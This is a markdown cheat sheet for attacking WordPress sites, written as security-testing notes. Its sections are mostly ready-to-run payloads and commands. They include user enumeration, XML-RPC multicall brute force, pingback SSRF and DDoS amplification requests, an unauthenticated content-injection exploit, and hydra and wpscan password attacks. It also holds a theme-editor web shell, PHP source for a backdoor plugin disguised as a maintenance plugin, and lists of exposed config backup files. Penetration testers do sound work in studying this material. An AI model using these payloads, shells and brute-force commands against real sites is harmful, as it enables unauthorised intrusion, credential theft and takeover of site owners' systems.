# WordPress Security Testing

## Overview

WordPress powers a large portion of the web, making it a prime target. Common attack vectors include vulnerable plugins/themes, XML-RPC abuse, REST API enumeration, weak credentials, and misconfigurations.

## Reconnaissance

### Version Detection

```bash
# Meta generator tag
curl -s https://target.com/ | grep -i "generator"
# <meta name="generator" content="WordPress 6.4.2" />

# Readme file
curl -s https://target.com/readme.html

# RSS feed
curl -s https://target.com/feed/ | grep -i "generator"

# Login page source
curl -s https://target.com/wp-login.php | grep "ver="

# CSS/JS version parameters
curl -s https://target.com/ | grep -oP 'ver=[\d.]+'
```

### Default Paths and Files

```
/wp-login.php               # Login page
/wp-admin/                   # Admin dashboard (redirects to login)
/wp-admin/install.php        # Installation page (if not installed)
/wp-content/                 # Content directory
/wp-content/plugins/         # Plugins directory
/wp-content/themes/          # Themes directory
/wp-content/uploads/         # Uploaded files
/wp-includes/                # Core includes
/wp-json/                    # REST API root
/wp-config.php               # Configuration (should return blank)
/wp-config.php.bak           # Backup config (common misconfiguration)
/wp-config.php~              # Editor backup
/wp-config.php.save          # Vim recovery
/wp-config.txt               # Renamed config
/.wp-config.php.swp          # Vim swap file
/wp-cron.php                 # WP-Cron
/xmlrpc.php                  # XML-RPC endpoint
/wp-trackback.php            # Trackback
/wp-links-opml.php           # OPML export
/wp-sitemap.xml              # Sitemap (WP 5.5+)
/license.txt                 # License (reveals version)
/debug.log                   # Debug log (if WP_DEBUG_LOG enabled)
/wp-content/debug.log        # Alternative debug log location
```

## User Enumeration

### Author Archive Method

```bash
# Iterate author IDs
curl -s -L https://target.com/?author=1
curl -s -L https://target.com/?author=2
curl -s -L https://target.com/?author=3
# Redirects to /author/username/ revealing the username

# Automated
for i in $(seq 1 20); do
  curl -s -L -o /dev/null -w "%{url_effective}\n" "https://target.com/?author=$i"
done
```

### REST API Method

```bash
# WP REST API (enabled by default since WP 4.7)
curl -s https://target.com/wp-json/wp/v2/users | jq '.[].slug'
curl -s https://target.com/wp-json/wp/v2/users | jq '.[] | {id, slug, name}'

# If blocked, try alternate paths
curl -s https://target.com/?rest_route=/wp/v2/users
```

### Login Error Messages

```bash
# WordPress reveals if username exists
# "Invalid username" vs "The password you entered for the username X is incorrect"
curl -s -X POST https://target.com/wp-login.php \
  -d "log=admin&pwd=wrongpass&wp-submit=Log+In"
```

### WPScan Enumeration

```bash
# Enumerate users
wpscan --url https://target.com -e u

# Enumerate users with specific range
wpscan --url https://target.com -e u1-100
```

## XML-RPC Abuse

### Check if Enabled

```bash
curl -s -X POST https://target.com/xmlrpc.php \
  -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>'
```

### Credential Brute Force (Multicall)

XML-RPC allows multiple authentication attempts in a single request, bypassing rate limiting:

```xml
<?xml version="1.0"?>
<methodCall>
  <methodName>system.multicall</methodName>
  <params>
    <param><value><array><data>
      <value><struct>
        <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
        <member><name>params</name><value><array><data>
          <value><string>admin</string></value>
          <value><string>password1</string></value>
        </data></array></value></member>
      </struct></value>
      <value><struct>
        <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
        <member><name>params</name><value><array><data>
          <value><string>admin</string></value>
          <value><string>password2</string></value>
        </data></array></value></member>
      </struct></value>
      <value><struct>
        <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
        <member><name>params</name><value><array><data>
          <value><string>admin</string></value>
          <value><string>password3</string></value>
        </data></array></value></member>
      </struct></value>
    </data></array></value></param>
  </params>
</methodCall>
```

### SSRF via XML-RPC Pingback

```xml
<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>http://attacker-or-internal-host.com/</string></value></param>
    <param><value><string>https://target.com/some-valid-post</string></value></param>
  </params>
</methodCall>
```

### DDoS Amplification via Pingback

```xml
<!-- Use target to send requests to victim -->
<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>http://victim.com/</string></value></param>
    <param><value><string>https://target.com/valid-post-url</string></value></param>
  </params>
</methodCall>
```

## REST API Exploitation

### Information Disclosure

```bash
# List posts (including drafts if authenticated)
curl -s https://target.com/wp-json/wp/v2/posts?status=draft

# List pages
curl -s https://target.com/wp-json/wp/v2/pages

# List media
curl -s https://target.com/wp-json/wp/v2/media

# List categories/tags
curl -s https://target.com/wp-json/wp/v2/categories
curl -s https://target.com/wp-json/wp/v2/tags

# Application passwords (WP 5.6+)
curl -s https://target.com/wp-json/wp/v2/users/me -u "admin:XXXX XXXX XXXX XXXX XXXX XXXX"

# Search
curl -s "https://target.com/wp-json/wp/v2/search?search=password&type=post"
```

### Unauthenticated Content Injection (CVE-2017-1001000)

WordPress 4.7.0-4.7.1:
```bash
# Modify any post content without authentication
curl -X POST "https://target.com/wp-json/wp/v2/posts/1?id=1abc" \
  -d '{"content": "Hacked"}'
```

## Plugin and Theme Enumeration

### Passive Detection

```bash
# Check page source for plugin/theme references
curl -s https://target.com/ | grep -oP '/wp-content/plugins/[^/]+' | sort -u
curl -s https://target.com/ | grep -oP '/wp-content/themes/[^/]+' | sort -u
```

### Active Enumeration

```bash
# Check known plugin paths
curl -s -o /dev/null -w "%{http_code}" https://target.com/wp-content/plugins/akismet/readme.txt
curl -s -o /dev/null -w "%{http_code}" https://target.com/wp-content/plugins/contact-form-7/readme.txt

# WPScan plugin/theme enumeration
wpscan --url https://target.com -e ap     # All plugins
wpscan --url https://target.com -e vp     # Vulnerable plugins
wpscan --url https://target.com -e at     # All themes
wpscan --url https://target.com -e vt     # Vulnerable themes

# Plugin version from readme.txt
curl -s https://target.com/wp-content/plugins/PLUGIN_NAME/readme.txt | head -20
```

### Common Vulnerable Plugins

```
# These plugins have had notable vulnerabilities:
- Contact Form 7 (SQLi, file upload)
- Elementor (RCE, privilege escalation)
- WPBakery Page Builder (XSS, LFI)
- Yoast SEO (SQLi, XSS)
- WooCommerce (SQLi, IDOR)
- Wordfence (bypass techniques)
- All in One SEO Pack (privilege escalation)
- NextGEN Gallery (SQLi, LFI)
- Duplicator (arbitrary file download)
- File Manager (RCE - CVE-2020-25213)
- WP GDPR Compliance (privilege escalation)
- ThemeGrill Demo Importer (database wipe)
- InfiniteWP Client (authentication bypass)
```

## Brute Force Login

```bash
# WPScan brute force
wpscan --url https://target.com -U admin -P /usr/share/wordlists/rockyou.txt

# With multiple usernames
wpscan --url https://target.com -U users.txt -P passwords.txt

# Hydra
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:incorrect"

# XML-RPC brute force (bypasses login rate limiting)
wpscan --url https://target.com -U admin -P passwords.txt --password-attack xmlrpc
```

## Post-Authentication Exploitation

### Theme Editor RCE

```
1. Log in as admin
2. Go to Appearance -> Theme Editor (or Theme File Editor)
3. Edit 404.php of the active theme
4. Insert: <?php system($_GET['cmd']); ?>
5. Access: https://target.com/wp-content/themes/THEME_NAME/404.php?cmd=id
```

### Plugin Upload RCE

```
1. Log in as admin
2. Go to Plugins -> Add New -> Upload Plugin
3. Upload a malicious plugin ZIP containing a PHP shell
4. Activate the plugin
5. Access the shell at: /wp-content/plugins/PLUGIN_NAME/shell.php
```

### Malicious Plugin Creation

```php
<?php
/*
Plugin Name: Backdoor
Description: Maintenance plugin
Version: 1.0
*/
system($_GET['cmd']);
?>
```

```bash
# Create plugin ZIP
zip backdoor.zip backdoor.php
# Upload via admin panel or WP-CLI
```

## wp-config.php Exposure

### Common Backup Files to Check

```
/wp-config.php.bak
/wp-config.php~
/wp-config.php.old
/wp-config.php.save
/wp-config.php.swp
/wp-config.php.swo
/.wp-config.php.swp
/wp-config.php.orig
/wp-config.php.dist
/wp-config.php.txt
/wp-config.bak
/wp-config.old
/wp-config.txt
```

### What wp-config.php Contains

```php
// Database credentials
define('DB_NAME', 'wordpress');
define('DB_USER', 'wp_user');
define('DB_PASSWORD', 'secret_password');
define('DB_HOST', 'localhost');

// Authentication keys and salts (can be used to forge cookies)
define('AUTH_KEY', '...');
define('SECURE_AUTH_KEY', '...');
define('LOGGED_IN_KEY', '...');
define('NONCE_KEY', '...');

// Table prefix
$table_prefix = 'wp_';

// Debug mode
define('WP_DEBUG', true);
define('WP_DEBUG_LOG', true);  // Creates debug.log
```

## WPScan Comprehensive Scan

```bash
# Full scan with API token
wpscan --url https://target.com \
  --api-token YOUR_TOKEN \
  -e u,vp,vt,cb,dbe \
  --plugins-detection aggressive

# Options:
# -e u     = enumerate users
# -e vp    = vulnerable plugins
# -e vt    = vulnerable themes
# -e cb    = config backups
# -e dbe   = database exports
# --plugins-detection aggressive = check more plugins
```

## Tools

- **WPScan**: WordPress-specific vulnerability scanner
- **Nuclei**: With WordPress templates for automated scanning
- **Burp Suite**: Manual testing, plugin discovery, brute force
- **wp-cli**: WordPress command-line interface (post-exploitation)
- **xmlrpc-bruteforcer**: Specialized XML-RPC brute force tool
- **wpscan-reporting**: Generate reports from WPScan results
